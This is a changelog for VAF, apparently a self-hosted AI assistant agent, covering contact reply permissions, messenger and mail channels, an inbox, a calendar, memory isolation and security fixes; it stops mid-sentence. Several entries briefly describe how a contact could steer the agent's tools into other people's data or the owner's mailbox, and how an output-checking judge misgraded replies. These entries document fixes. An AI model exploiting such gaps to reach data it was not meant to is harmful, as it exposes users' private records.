- **"Let the agent reply" is one switch that tells you the truth, and the 72 hour reply
  window is gone.** Whether your agent answers somebody was a yes-or-no flag, and its "no"
  meant two different things: "I switched this person off" and "nobody ever decided". The
  channel sync had written that same "no" for every chat it had ever named, so the two could
  not be told apart. Each person now carries **allowed** (answered on every channel where you
  have their address, even with that channel's Inbound off), **blocked** (answered nowhere,
  even with Inbound on) or **the channel decides**, the state a new or synced record starts
  in. **Read this one if you upgrade:** your existing contacts keep their yes as **allowed**,
  and every "no" becomes "the channel decides", because none of them was ever a refusal you
  typed. That means somebody you had switched off IS answered once you open Inbound for their
  channel; block the ones you meant to refuse, in the contact book or in the channel window.
  What you see there is one switch per person, **Let the agent reply**, because the question
  you are asking is one: does my agent answer this person right now. It is on for somebody you
  allowed and for somebody the open Inbound answers, the line under it says which of the two
  decided, and switching it off keeps them out for good, so it holds when you open that
  channel again. The switch shows what is true rather than what is written down: a Telegram
  bot with two accounts paired on it and a WhatsApp number set to send-only answer nobody, and
  the contact book used to promise an answer in both cases. A chat in the WhatsApp window
  whose number is in your book carries the same switch and says "Saved as a contact". The Inbound switch now writes one field and no permission: it used
  to switch every contact of that channel on in every book on this machine, which survived
  switching it off again. And a message from your agent no longer opens a door: for three days
  after any message it sent, the recipient could write in and be answered, on channels you had
  closed (one `send_whatsapp` was enough). What the agent may answer is your own decision about
  the person plus the channel switch, nothing else. `whatsapp_config.reply_window_hours` stays
  as a display value in the WhatsApp window and admits nobody, and the two expert keys in
  `config.json` that said the same thing as a contact's own state (`permissive`,
  `allow_contact_fallback`) are gone; an old config with them keeps working and grants nothing.
  Blocking a person is recorded in the security log as a block, which it never was before: the
  two states were compared as truthy values, so the single most security-relevant change on a
  contact went unrecorded. The security overview also counts the mail channel as part of the
  perimeter now: an open mail Inbound answers verified strangers, and the check that asks "can
  somebody nobody authorized talk to the agent" listed only the three messengers.
- **A contact's answer no longer draws on your whole memory.** A Front Office turn used to
  search the owner's general memory, learned documents included, and relied on the prompt
  to keep private details back. It now reads the Front Office knowledge and what it learned
  inside that chat, and your general memory only when you switch "Also use my general
  memory" on in the Front Office window.
- **The Front Office knowledge list reads only the caller's rows.** A caller whose scope
  could not be resolved to a UUID was listed with no scope filter at all, which on the
  default install (the data connection is the owner role, which bypasses row-level
  security) returned every user's Front Office documents. Such a caller now sees exactly
  the rows learned without a scope, the same fail-closed rule the memory store applies.

- **The local backend runs the llama.cpp build pinned with the release, verified by hash.**
  `vaf/core/llama_server_pin.json` names the build and the SHA-256 of every release asset
  the launcher may pick (recorded by `scripts/pin_llama_cpp.py` from the release API and
  cross-checked against llama.cpp's provenance attestation); the download streams through
  a verified-download primitive and bytes that hash differently are refused before anything
  is unpacked, so a release asset replaced after the pin or a poisoned mirror never runs.
  VAF never updates llama.cpp on its own any more: a newer build arrives with the VAF release
  that carries a new manifest, and an installed build whose number differs from the pin is
  replaced on the next start. `vaf info` shows the installed and the pinned build.

### Fixed

- **A mail draft is never released for an account you no longer have.** Sending it said the
  next outbox run would take it, and no run ever could: nothing delivers a mail for an account
  that is not set up any more. The draft now stays where it is and says so. A send that was
  handed to the server and never confirmed also says the same thing every time you try it,
  instead of showing the server's own words once and the explanation afterwards.
- **A WhatsApp sender is no longer admitted through a door that answers nobody.** With
  WhatsApp set to send-only, an open Inbound still wrote "added by the open Front Office" into
  your contact book and your security log, for people the agent would never answer.
- **The confirming button in a dialog is black in dark mode, not dark blue.** It wore
  Tailwind's cool grey, which is a dark navy, and that button is the only place in the app
  where the colour is visible at all in dark mode: every other one turns light there.
- **A finished answer is never taken off the screen again.** The anti-confabulation check
  could misjudge a correct reply and erased it in the same move, so the user was left with
  the model's own thinking about the correction instead of the answer. It now keeps any reply
  that is an answer and appends its correction below it, and only a generation with nothing
  answer-shaped in it is still retracted. The check itself was misjudging for three reasons,
  all fixed: it graded the model's thinking instead of the visible reply; it saw only the
  first few tool results of the turn, so on a long turn the write it was asked about was
  outside its view (every result of the turn is now included, and a write result is never
  shortened away); and a judge that merely weighed the word "ungrounded" while reasoning
  counted as a guilty verdict, after which the correction quoted a placeholder instead of the
  claim. A correction can no longer ask for a tool call that loop protection refuses, and a
  reply that only repeats the model's own reasoning now counts as no answer, which is what
  asks the model for a real one.
- **Inbound, after review.** An unresolved WhatsApp LID is no longer answered by an open
  Inbound (it has no number, so nothing can match it); a mail answer
  in send mode counts as answered only once it left; editing the agent's held draft
  replaces it instead of letting both leave; the inbox's draft buttons report a failed
  send instead of reloading as if it had left; a forwarded mail is no longer read as a
  bounce report (and a bounce forwarded inside a mail is not this mail's report); the
  reply cap counts whole mailboxes and honours `0`; the `none` verification profile
  trusts no header whatever id the account remembers; no graph edge crosses the Front
  Office lane on any write path. The Inbound window no longer explains the WhatsApp reply
  window under the switches.
- **A mail the agent sent for you now has a Sent copy and marks the mail it answered.**
  `send_mail`, `reply_mail` and `forward_mail` built and sent the wire bytes themselves,
  so on a plain IMAP account nothing was filed in Sent and the answered mail kept
  waiting in the inbox. They now queue through the same outbox as the compose window and
  deliver right away; the outbox files the Sent copy, remembers the Message-ID of every
  mail VAF sends (so our own mail coming back is recognised), and marks the answered mail
  when the reply has left. Message-IDs are minted on your own address's domain instead of
  the machine's hostname.
- **A contact saved by a LAN account could not reach the agent on Telegram.** The Telegram
  lookup read contact books by username only, so a book saved under the account's scope was
  never consulted; it reads the same keys as WhatsApp and the dashboards now.
- **A tool name the model made up is answered with the right call, not only refused.** A
  model called `mark_task_done` as a tool; it is a parameter of `update_working_memory`, and
  the tool result it had just read told it to "call mark_task_done on it". The dispatch
  pipeline answered "Unknown tool" and nothing else, so the model took the other way out
  and confirmed a wipe of its task list instead of marking two finished steps done. The
  refusal now says which tool carries that parameter and spells out the call with the value
  the model passed, a misspelt tool name gets the closest names with their signatures, and
  a name nowhere near is pointed at `search_tools`. The task-list guard names the real call
  for one step and for all of them, and the prompt texts that wrote the parameter like a
  tool were reworded the same way. Every lane on the shared pipeline gets this, embedders
  included.
- **A tool call the model wrote as text with a space after DeepSeek's special token ran
  nothing and was shown raw.** The recovery for `<｜｜DSML｜｜invoke ...>` expected the tag name
  to follow the token directly and the batch to be wrapped in `tool_calls`; a reply with
  `<｜｜DSML｜｜ invoke ...>` and a bare `calls` wrapper matched no dialect, so three mail
  searches were never run and the user got the markup as the answer. Both forms are read
  and stripped now.

- **A fresh install downloaded a llama.cpp build from 2024.** The launcher used to ask GitHub
  for the "latest" llama.cpp release; since September 2026 that is a semver release without
  binaries, so it found nothing and fell back, silently, to a pinned `b4320` from December
  2024, which cannot load current models. The pin above replaces that lookup. Along the way:
  Windows NVIDIA gets the CUDA runtime archive of the same version as its binary (the 12.4
  runtime next to a 13.3 binary left it without DLLs), Windows AMD finds the renamed ROCm
  build, and Linux on arm64 gets its own builds.
- **The desktop app can update itself from Settings on every platform, and comes back
  the way it was started.** The update button refused any VAF without a service pid
  record, which is every desktop launch on macOS, Linux and Windows: the app shortcut,
  `run_vaf.sh` and a bare `vaf tray --no-top` write none. The advice it gave would have
  brought the app back without its window and tray icon, as `vaf restart` also did. The
  running VAF now records how it was started, so `vaf stop`, `vaf status`, `vaf restart`
  and the updater address that process and start it again in the same mode: windowed
  stays windowed, headless stays headless. The stop also survives the tray's own shutdown
  sweep, which used to reach the process doing the stopping, the updater included, and
  the liveness probe behind `vaf status` no longer uses a call that terminates the
  process on Windows.
- **Inbox rail: the view rows line up again.** "Waits for you" carried a leading amber dot
  that none of its three sibling rows had, so its label sat further right than theirs, and
  the dot was drawn even while nothing was waiting. The count on the right carries that
  signal on its own, amber while somebody waits.
- **An inbox row without a preview is as tall as its neighbours.** A room invitation, and a
  room nobody has spoken in, carry no preview text, and that row lost the whole line: it
  stood 17px shorter than the rows around it with its name and its chips riding up. The
  preview line keeps its height now, the way the same row in the channel windows always has.

## [0.1.0a28] - 2026-09-14

### Added

- **The security log records who was let in.** Registering an owner number for WhatsApp,
  binding a LID chat to an allowed number, adding a Telegram whitelist or relay entry,
  setting the Discord admin, and switching a contact's "can reach your assistant" flag are
  security events now (`channel_paired`, `channel_unpaired`, `contact_access_changed`),
  with who made the change and what changed. Removing an entry is recorded the same way.
- **The inbox, first the ground under it.** The channel message store keeps the person's own
  state per chat next to the messages (`chat_marks`: when they last opened it, when they
  marked it done, when the agent asked them about it), answers every conversation list from
  one grouped statement instead of a query per chat, and announces `inbox_changed` to the
  person's browsers on every write, throttled so a history sync tells them once and once more
  at the end. A store that already holds history starts with every chat read. Room rows carry
  when they last spoke and what was said; mail thread rows carry the newest message's id,
  folder and answered mark. When the agent asks the owner a question about a contact's chat
  (the Front Office back-channel), that chat is marked as waiting for the owner until they
  open the chat or answer, or the agent writes to the contact again.
  `vaf inbox list` prints the same rows from the terminal, behind the session door.
  The agent has one `inbox` tool for the same rows (`channel`, `view`, `max_chats`, `query`), with
  the next-step hint and the mail IDs block the mail listing carried.
  `GET /api/inbox` (rows, counts, per-channel status), `GET /api/inbox/summary` (the badge),
  `GET /api/inbox/history` and `POST /api/inbox/marks` serve the window. The WhatsApp,
  Telegram and Discord dashboards read the same rows: the count shown per chat is the store's
  count (no longer the session file's), each chat carries `unread`, `waits`, `done` and the
  newest message, the WhatsApp Conversation badge is computed from the same rows instead of
  asking the bridge, and the Discord payload carries `sessions`. `GET /api/mail/threads` rows
  carry `waits` and `done`, and a mail sync that changed something or a read-flag change
  announces `inbox_changed`.
  Inside every channel window and the mail window the same signal is visible: each row carries
  the unread pill (the mail window's red one, now the one token everywhere), the amber "Waits
  for you" chip (its tooltip says when the agent asked you), "Agent answered" or "Done"; the
  list header's right side turns into an "N waiting for you" button that jumps to the next
  waiting chat; the conversation header repeats the chip; and opening a chat marks it read on
  every surface and takes it off "waits for you": you read it, you decide whether to answer.
  The shell now exports its bubbles, history hook and chips, so
  the inbox window reads them instead of copying them, and the compose box the WhatsApp
  window uses.
  And the inbox itself: a fourth row in the sidebar footer, between the calendar and the
  logs, with a badge (the amber count of conversations waiting for you, or a red dot when
  something is unread). The window has a rail (views, channels, group and done toggles,
  channel status), a list (search over every channel, one row per conversation with the chip
  line and the lane that answers there) and a preview (the conversation, the note when the
  agent asked you, "open in the channel window" which lands in the WhatsApp, Telegram or
  Discord window or on the mail thread, and "write a draft", which opens the channel window
  on the chat and starts the Composer there; there is no done button and no per-row read
  button, reading is the decision). It refetches on the signal, never on a timer; on a
  phone the rail is a chip strip and the panes take turns. Seven catalogues carry the strings.
  Whether the last message asks for an answer is read from its text, without a model: a
  "danke", a "bis später" or a thumbs-up waits for nobody, a question or a request does,
  and `inbox_waits_threshold` (default 0.6) is the line between them. The reason a chat
  waits is said in one sentence in the inbox and in the channel windows ("The last message
  came from Alice, still unanswered"). A deferral ("ich sag dir morgen Bescheid"), a short
  confirmation ("10 Uhr passt"), a closer behind a greeting ("Hallo Max, danke dir") and a
  mass-mail salutation ("Dear DeepSeek API user") wait for nobody either; a question
  without its mark ("kommst du morgen", "ja und du") and a problem report ("der Link
  funktioniert nicht") do. The rail's numbers describe the whole inbox whatever one channel the list is
  narrowed to (they read as 0 for every other channel before). A mail from a no-reply or
  notification address, a newsletter, a status page or a non-primary Gmail category never
  waits. The inbox has no input field of its own: "Write a draft" opens the channel window
  on the chat and the Composer starts writing there. "Mark all as read" sits above the
  inbox's search field next to the refresh symbol (the list's actions over the list, not
  in the window header) and reads every conversation of the selected channel (or all of
  them) at once, groups and rooms as the toggle says; the view and the search do not
  narrow it. Each channel window has the same row above its chat list, "All read" for its
  own channel. Opening a room row in the inbox reads the room too.
  Bulk mail is not inbox material: a mail thread under a promotions, social, updates or
  forums tab (the provider's or the person's own label in the mail client), in the Junk
  folder, or, without a category, from a no-reply or newsletter sender stays out of the
  inbox's list and counts unless the toggle "Show bulk mail" asks; the
  agent's tool has `include_bulk`, the command line `--bulk`. The window wears the dark
  theme's own tokens: "Write a draft" is the light neutral emphasis button, the toggles
  the theme's track and knob, our own bubbles a neutral surface; the channel squares keep
  their colours. The channel list carries its own "All channels" entry, because the view's
  "All" is a view and a list narrowed to WhatsApp had no visible way back; closing the
  window widens the list again. A reply you send from the agent number's own phone is
  stored as your own message (the bridge hands it over with its text, its time and the
  resolved number now, knows its own echoes by id, and the history import tells the
  phone's sends from the bridge's own by the id shape, keeps what a stored row says and
  adds no second row for a message the send path already stored), so the inbox shows it
  and no longer credits it to the agent; inbound messages carry their own time, so a
  backlog keeps its order. A primary mail thread behind a wall of newsletters reaches the
  inbox: the mail lane pages on, five pages of 200 at most, until it holds 200 primary
  threads (behind more than 1000 newer bulk threads it still does not; the bulk toggle
  shows the newest 200 threads regardless).
- **A messenger chat has its own memory.** What the agent learns inside a chat with a
  contact is stored in that chat's own namespace (`source = chat/<session id>`), which every
  ordinary lookup of your agent leaves out in SQL, in both lanes of the hybrid search. Only
  a turn inside that chat and the WhatsApp Composer for that chat read it, on top of your
  general memory. The namespace switch is a parameter of the search and is never read from
  a request body, an update cannot move a memory across the boundary, and auto-connect never
  crosses it. The Memory page shows one node per chat ("WhatsApp: Alice") with every memory
  learned there linked to it; clicking it pins those memories in the search panel like a tag
  does, and the chat details offer one delete that empties the whole namespace, permanently.
  The chat details are the first strings on the Memory page that come from the language
  catalogues; the rest of that page is still English. Learning from a contact's chat is bound
  to "the agent may answer in this chat": a Front Office contact or an open conversation
  compacts on the usual interval into its namespace (facts about the person and what was
  agreed, read from the stored transcript), relay contacts and stored-only messages learn
  nowhere, and the owner's profile cache never carries a contact's facts. This replaces the
  rule that contact chats were never written to memory at all. The WhatsApp Composer
  drafting for such a chat knows what the agent learned there; the mail Composer never
  reaches a chat's namespace.
- **Undo and redo in every editor.** The document editor (the DOCX path and the HTML
  path), the code viewer and the custom tool editor have Undo and Redo buttons, and answer
  Ctrl+Z, Ctrl+Y and Ctrl+Shift+Z (Cmd on a Mac) while the keyboard is inside them; the
  buttons' tooltips name the keys of the keyboard in front of the person (Command on a Mac,
  the localized Control key elsewhere). The
  DOCX editor keeps its own history over the document model: a paragraph edit is one step
  per leaving the box (while the box is focused, the browser's own undo over the keystrokes
  applies first), a formatting change or an added or deleted block is one step each, typing
  into a table cell or the font name coalesces into one step, and an agent's edit of the
  open document can be taken back too. The HTML editor and the two Monaco editors drive
  the browser's or Monaco's own history, so the buttons do exactly what the shortcuts do.
- **Answer WhatsApp chats yourself, with a Composer.** In the WhatsApp window, a chat the
  agent does not answer (a sender nobody allowed, or the whole channel with inbound to
  the agent switched off) now has a compose box under the conversation: what you type is
  sent from your agent's number, and your own message opens no reply window for the
  agent. To the right, the Composer drafts a reply into that box the way the mail
  window's does: say what it should say or what to pay attention to, it reads the stored
  chat, matches the tone this number writes in, uses what VAF remembers about you,
  refines on follow-ups, keeps each chat's exchange while the window is open, and never
  sends anything itself. The Composer is now one shared
  lane for the mail window and the messenger windows (`vaf/core/composer.py`,
  `vaf/core/composer_lane.py`); the `mail_composer_*` keys govern both.
- **The VAF calendar.** Appointments live in a calendar of VAF's own (one store per user,
  `calendar.db`), the calendar window in the sidebar footer shows them beside the
  automations (a month grid with dots for both, a day view with an all-day row, an events
  lane and an automations lane, an event popup with linked contacts, location, reminder and
  a switch for the connected calendar), the agent's four calendar tools work on it offline,
  and the reminders of its events fire from the scheduler on the main channel with a Web UI
  notification. A connected Google Calendar or Outlook account is a sync source: pulled
  every few minutes (window and cadence configurable), VAF-created events written back
  unless kept internal, deletions carried both ways, cancelled instances mirrored, the
  newer change winning a conflict, a dead token parking the account until it is renewed.
  The Calendar Dashboard is the sync settings (accounts with their state, the switch per
  account, which account new events go to, the default reminder, sync now). New admin-only
  keys `calendar_sync_interval_minutes`, `calendar_sync_past_days`,
  `calendar_sync_future_days` and `calendar_sync_push_enabled`; the event, sync and settings
  routes under `/api/calendar`; the `calendar_changed` WebSocket frame.

### Removed

- **`colorama`, `shellingham` and `pytest-mock` are no longer dependencies.** Nothing imported
  them: typer carries shellingham itself from 0.12 (now the floor), colorama is a Windows-only
  transitive dependency of typer and tqdm, and pytest-mock was unused since the day it was
  added. `setuptools` is declared for the wheel guard instead of arriving through torch.

- **`sentence-transformers` is gone, and with it torch and the CUDA runtime wheels (about
  1.5 GB).** It was a fallback that could never succeed: both supported embedding models
  resolve to ONNX-only repositories, so the ONNX engine is the only path now, and an
  unsupported `memory_embedding_model` value is refused with an error naming the supported
  ones. `transformers` (the voice turn judge's feature extractor) is declared explicitly.

- **The web UI's top-level `styled-jsx` copy.** It was the leftover of a one-day Babel
  experiment; Next.js keeps its own pinned copy.

- The four per-channel listing tools `whatsapp_inbox`, `telegram_inbox`, `discord_inbox` and
  `mail_inbox`: one `inbox` tool with a channel filter lists every conversation from the same
  rows the inbox window shows. The per-channel read and search tools stay. The tool-output
  compression list names `inbox` now, so the Discord lane joins it, which the old
  `discord_inbox` never did. Learned tool records that named the old tools go stale until
  retrained.

### Changed

- **A stranger's message is no longer a security event.** Every messenger sender the
  agent refused to answer was mirrored into the security log as `channel_rejected`, and
  since the only reason the ingress policy ever refuses is "not paired", that meant every
  ordinary WhatsApp message from someone not on the whitelist lit the red dot on the Logs
  button and pushed the real signals (failed logins, refused tokens, blocked skills) down
  between hundreds of identical lines. The drop is now recorded in the channel's own
  inbound log (`whatsapp_inbound`, `telegram_inbound`, `discord_inbound`), written with
  debug logging off too, one line per sender and throttle window. The Overview's channel
  module shows the perimeter's posture (enabled, mode, paired senders) and no longer
  counts or lists rejected senders; those chats sit in the channel windows and the inbox.
- **A contact's appointments are calendar events.** "Termin hinzufügen" in the contact
  window creates an event of the user's calendar linked to the contact, with a reminder;
  the contact's card, `get_contact`, the Front Office block and the timeline read them
  from the calendar, an appointment opens the calendar window on its day, and a record's
  older event list is moved into the calendar the first time the calendar is opened.
- **The calendar tools no longer need a connected account.** `create_calendar_event` takes
  `location`, `contact` or `contact_id` (an ambiguous name is asked back), `internal_only`
  and the reminder default from the user's settings; `update_calendar_event` takes
  `location` and a reminder of 0 to remove one; a bare date books an all-day event; times
  are read and printed in the user's timezone. The three Whare Wananga records of the
  calendar tools are stale until retrained (Tools window, or `vaf ww retrain --pending`).
- **The "Automation Calendar" is the calendar window** ("Kalender"); its strings come from
  the catalogues and Escape goes through the shared layer registry.
- **The calendar window says which lane is which.** The day view carries a sticky header
  naming the appointments lane and the automations lane, the automations lane is tinted
  grey all the way down with lightning chips, an empty hovered hour says what a click
  creates there, the current hour is framed in red across all three columns with the time
  under its label (the marker the automation calendar always had), and the month grid
  carries a legend for its blue and grey dots.
- **The mail sync supervisor runs on a shared supervisor base** (`vaf/core/sync_supervisor.py`)
  and starts once per process; it started twice under TLS, once per server lifespan.
- **The Contacts window is a small CRM now.** It opens as wide as the channel windows.
  The list on the left searches name, number, address, company and tags, filters by
  status chips that carry counts, sorts by last contact or by name, and a hover checkbox
  opens a bulk bar to set a status, add a tag or delete several contacts at once. The
  record on the right shows the initials, company and role, the status as a pill (typed
  freely, with the known values offered), tags with an inline input, quick actions
  ("WhatsApp-Chat öffnen", "Telegram-Chat öffnen", Notiz, Termin, edit, delete) and the
  "Agent darf antworten" switch, which asks before it turns on. One activity timeline
  merges the stored WhatsApp, Telegram and Discord messages, the mails exchanged with the
  person, the notes, the events and the record's own creation, newest first, with tabs
  per kind and an "Ältere Einträge laden" pill at the end. Cards on the right carry the
  channels (with a copy button), the file (company, role, language, how to address,
  birthday with the days to go, source and since when), the upcoming events (own and from
  the calendar) and the key figures (messages, of those from the agent, oldest stored
  message, last contact). "WhatsApp-Chat öffnen" jumps into the WhatsApp window with that
  chat selected; a contact whose number has no stored chat gets a note there instead of
  an empty pane. Every string of the window comes from the message catalogues in all seven
  languages; every confirmation is the house dialog instead of the browser's, and a
  confirmation that deletes something carries a red confirming button.
- **A contact carries company, role, tags, a source and a creation date.** The agent's
  `create_contact` and `update_contact` accept company, role and comma-separated tags,
  `list_contacts` filters by tag, and `get_contact` reports company, role, tags, since when
  and from where the record exists, and the newest stored messages and mails with the
  person, so "what did we last discuss with X" is one call. Records that predate the
  fields show the date of their oldest channel link. New routes: the timeline
  (`GET /api/contacts/{id}/timeline`), the tag suggestions, and the two bulk endpoints.
- **WhatsApp is the agent's own number now.** The account you link by QR code is your
  agent's WhatsApp number: the agent writes to contacts and other people from it, and
  nobody chats with the agent from that phone (its own "message yourself" chat is
  dropped). The setup wizard no longer registers the linked number as yours; instead it
  offers, optionally, to register the number you chat from. With that number registered
  the agent can reach you on WhatsApp and you get the full agent from it, like on
  Telegram; without it the agent is outbound only. Anyone the agent wrote to may reply
  for 72 hours (`whatsapp_config.reply_window_hours`, `0` switches it off) and is
  answered in Front Office mode, with the owner informed as before. The dashboard shows
  the agent number, your registered number and a badge per chat (Owner, Contact,
  Conversation, Read-only). Installs from the old model lose the linked number from the
  whitelist on the next connect and get a notification saying so. The connection is no
  longer marked "Coming Soon". The wizard's first step is translated into all seven
  interface languages and carries a warning that WhatsApp's terms of service do not allow
  automated use of a regular account and that the linked number can be restricted or
  banned, so only a number one can afford to lose should be linked. The fallback that let one user's WhatsApp process run on
  another user's credentials is gone.

- **A connection card opens on click.** In Settings, Connections, clicking the name or
  icon of a connection opens what its gear opened: the dashboard when it is set up, the
  setup when it is not. The gear stays for those used to it. On hover the card's edge
  darkens instead of a box lighting up in its middle.

- **Telegram and Discord get the same window.** One shared channel shell now carries all
  three messenger dashboards: chats on the left with a badge (Telegram: Full access,
  Relay, Read-only; Discord: the paired admin), the conversation in the middle, a gear
  with the settings (bot and bridge state, paired users and relay contacts for Telegram;
  Developer Portal, bridge switch, admin and recent activity for Discord). Both windows
  are translated into the seven interface languages.

- **The WhatsApp window is laid out like the mail client.** Chats on the left with the
  newest message as preview, the active conversation in the middle as bubbles with day
  separators and an in-chat search, and a gear that opens the settings: agent number
  with restart and re-link, your own number, who else may write, the reply window and
  the send-only switch, activity. A chat WhatsApp has not resolved to a number yet gets
  an "Assign number" input instead of a config hint, and a conversation can be turned into
  a contact with one button. The whole window is translated into the seven interface
  languages. The conversation shows the WhatsApp messages themselves, from the message
  store the bridge fills (history sync, incoming, sent); it used to show the agent's own
  session transcript, which is empty for every chat the agent has not answered in yet,
  so a freshly linked account listed 97 chats and showed none of their messages. A
  chat's header offers "Load older messages": one click asks the phone for up to 50
  messages older than the oldest one stored (WhatsApp's per-chat history request) and
  shows them once they arrived. Chats carry the names WhatsApp Web shows (the phone's
  contact name, a business name, or the name the person set for themselves) and their
  profile picture; a hidden picture falls back to the initials, and the bridge remembers
  both answers for a day so a private profile is not asked again on every render.

- **The WhatsApp conversation no longer flickers, and names survive a restart.** The
  pane fetched its messages in a loop (a fresh URL builder on every render re-armed the
  fetch), and pictures for newsletters and the status broadcast held the one-at-a-time
  picture lookup for its whole timeout, so a chat's messages appeared and vanished until
  the queue drained. Now the fetch runs once per chat, a late answer for a chat no longer
  selected is dropped, only people are asked for a picture, and WhatsApp's own "no
  picture" answers are remembered. The bridge keeps the names and the chat list it learned in a
  cache beside the credentials, and "Reload names from the phone" in the settings asks
  WhatsApp, one chat per second, for each stored conversation again, which is where the
  names travel (the account's contact collection itself carries none).

- **Status updates and newsletters are no longer "rejected senders".** A status post or a
  newsletter message used to run through the pairing check like a stranger's message and
  land in the security log as `channel_rejected` every few minutes. They are dropped
  before that check now, on both sides of the bridge.

- **A chat no longer shows the previous chat's messages for a moment, and an empty
  chat can still load its history.** Switching chats in a channel dashboard kept the
  old messages on screen until the new answer landed and then swapped them out, which
  read as "the chat loaded and vanished"; the pane clears on the switch now. The "load
  older messages" pill is there for a chat with nothing stored yet too, which is exactly
  the chat that needs it. The "let the agent reply" switch uses the same dark form as
  the other switches, where it was invisible before.

- **The channel dashboards search from the chat list, and the search fields no longer
  hide their own text.** The search over chats and contacts now sits at the top of the
  chat list, where a reader looks for it, instead of in the window header. Both search
  fields (the list and the in-chat search) drew the magnifier over the first letters,
  because the shared input style's padding was applied after the field's own; the
  order is fixed. The WhatsApp dashboard also knows the contact book: a chat whose
  number is already a contact no longer offers "add as contact" but says so and offers
  "let the agent reply" instead: a switch that asks once, in a dialog, whether the
  agent may talk to this person in Front Office mode, and that clears the flag again
  without a question. "Load older messages" moved from the conversation header into
  the message list itself, as a small pill where scrolling up lands, so the header
  keeps only what belongs to the person.

- **A contact has a status, dated notes and upcoming events.** The contact book grows
  into a small CRM: a free status label (lead, in contact, customer, archived, or your own
  word; the list filters by it), dated notes with their author (you or the agent), events
  attached to the person, and, when a calendar is connected, the calendar events that
  mention the person's name or address. The detail pane shows the last contact over any
  linked channel, the next event and the newest notes; `get_contact` tells the agent the
  same, `update_contact` can set the status and add a note or an event, and
  `list_contacts` filters by status. All of it lives inside the contact record, so it is
  isolated per user like the record itself. The contact tools also pass the caller's
  scope to the store now, where two of them wrote under the username alone.

- **WhatsApp fills the contact book.** A direct chat with a phone number and a name
  WhatsApp shows becomes a contact: matched by number when the person is already there
  (the link is recorded, a contact named after its number gets the real name), created
  with the WhatsApp name when not. Groups, newsletters, broadcasts and number-only chats
  stay out, and "Can reach your assistant" is never switched on by the sync. The Contacts
  window marks linked people with a WhatsApp icon and shows when the last contact was
  and under which name the person appears there; `get_contact` tells the agent the same.

- **The WhatsApp bridge survives the history sync after linking.** Right after a link,
  WhatsApp pushes hundreds of chat-list updates; the bridge wrote each one to its pipe
  synchronously, and when the reader had not drained the pipe yet the write failed with
  `EAGAIN` and took the whole Node process down one second after "connected" (the
  dashboard then showed "bridge running, WhatsApp not connected"). Writes now wait for
  the pipe instead of dying, and chat-list updates are coalesced into one line 300 ms
  after the last change.

- **The WhatsApp bridge installs its own Node dependencies.** Nobody has to run
  `npm install` in `vaf/whatsapp_node` any more: the first bridge start or QR login
  installs them from the lockfile, and `vaf update` refreshes them when a release moves
  the lockfile. The wizard shows "Preparing the WhatsApp bridge" while that runs and the
  npm error if it fails; the manual command stays the fallback for a machine without npm.

- **The sub-agent hotbar explains itself once, then gets out of the way.** The drawing
  that shows what picking a specialist does no longer takes a fixed third of the palette.
  It is a card floating over the tiles that appears by itself on the first visit, counts
  ten seconds down and leaves; the info button in the palette header brings it back.
  The tiles keep one fixed width and wrap, so a very wide window no longer stretches them.

- **The agent waits far longer before it asks again.** When a proactive question stays
  unanswered, the short "are you there?" reminder now goes out after 30 minutes instead
  of 3, and the agent stops chasing the question after 40 minutes instead of 10. The
  question itself is still remembered for 12 hours, so a late answer is understood the
  same way as before. Both timings remain configurable (`thinking_wait_nudge_minutes`,
  `thinking_wait_skip_minutes`).

### Security

- **Dependency advisories closed.** Next.js 16.3.5 (two critical advisories against 16.3.0:
  unauthenticated remote code execution on Windows-hosted servers, and through the image
  optimisation API with AVIF input), `sharp` 0.35.4 in the web app and in the WhatsApp bridge
  (libheif advisories), `js-yaml` 4.3.2 in the web build tooling (merge-key CPU exhaustion).
- **A user without contacts could read the local admin's contact book.** The contact
  store offered the admin's file as a fallback to every caller and walked past an empty
  file, so a user whose own book was missing or empty saw the admin's contacts, and the
  next write copied that book into the user's own file. The admin's file is a candidate
  for the admin only now.
- **Front Office hands out no read tools any more.** While the agent talks to a contact
  who may reach it, only the platform send tools and web search are available. The
  inboxes, chat readers, message search, memory search and save, and every mail tool
  reached your stores through a free argument, so a contact could have the agent look up
  another person or your mailbox. What the contact may know about their own record
  (channels, language, how to address, birthday, their own upcoming appointments) reaches
  the agent through the contact block; your notes about them never do.
- **Two WhatsApp read tools read the caller's own store.** `read_whatsapp_chat` and
  `find_whatsapp_messages` passed no scope to the message store, so a non-admin user read
  an empty file while the bridge had written the rows under the scope.

### Fixed
- Calendar window, dark mode: the paper-dot texture behind the to-do list and the notes kept its light-mode grey (an inline hex the folding palette never sees), so the dots outshone the text. The dot colour is the palette's own variable now and folds with the theme; light mode is unchanged.
- Web lock file: dropping the unused top-level `styled-jsx` also took next-intl's nested `@swc/helpers` entry out of `package-lock.json`, so `npm ci` refused the checkout on every platform. The entry is back, and the local pre-push check now validates the lock the way `npm ci` does.
- Front Office: `send_whatsapp` without `to_phone` was blocked while the agent handled a contact's message, so the owner back-channel never arrived when `main_messenger` is WhatsApp (the guard dated from the setup where the agent ran on the owner's own number). In Front Office the tool now sends only to the owner's registered number and refuses every other `to_phone`, which also closes the case where the agent messaged the contact through the tool on top of its reply.
- WhatsApp bridge: the echo match kept one pending text per chat, so the chunks of one long reply, all written before the first echo arrived, were credited to the person's phone as their own words. Every pending text is kept for the echo window now.
- `vaf inbox list`: an unknown `--channel` or `--view` is refused with the valid names instead of silently listing every channel.
- Inbox and channel windows: the search field's magnifier sits centred again; the toolbar move had dropped its vertical offset.
- Mail window: the draft jump armed the composer's auto draft before the reply prefill, so a failed prefill left it armed for the next composer the person opened by hand.
- Memory learning: the duplicate check before a learned fact is stored ran through the hybrid search, whose lexical lane admits any existing row sharing a single word, so a new fact could be dropped as a duplicate of an unrelated one. The check is a pure cosine search now, as the `memory_save` check always was.
- Telegram: a contact whose burst started with a voice message was answered as the owner, with the owner's full tool set, because the voice handler's pending record lacked the contact flag the text handler sets. Both records carry it now.
- WhatsApp window: the Memory Learning counter appeared under every chat, including read-only chats and chats the person writes in by hand, although only the owner's own chat with the agent answering is ever compacted. The counter now travels only for that chat, and where the compose box is shown it takes the footer's place, so the input sits at the bottom of the conversation.

- **Saving from the HTML document editor could miss what was typed.** The effect that
  writes the sheet removed the body's input listener on every content change and, when
  the change came from the sheet itself, returned without attaching it again. From the
  second keystroke on, nothing typed reached the state that Save, Download and the agent
  context read, until a toolbar button re-read the sheet. The listeners are now attached
  on every run, so typing, and the browser's undo and redo, are captured continuously.
- **The WhatsApp compose fields no longer show a scrollbar.** The compose box under the
  conversation and the Composer's instruction field were sized two pixels short of their
  own border, so a single line already overflowed and the browser drew a bar beside it.
  Both fields now grow with the text to three lines and scroll beyond that, without a
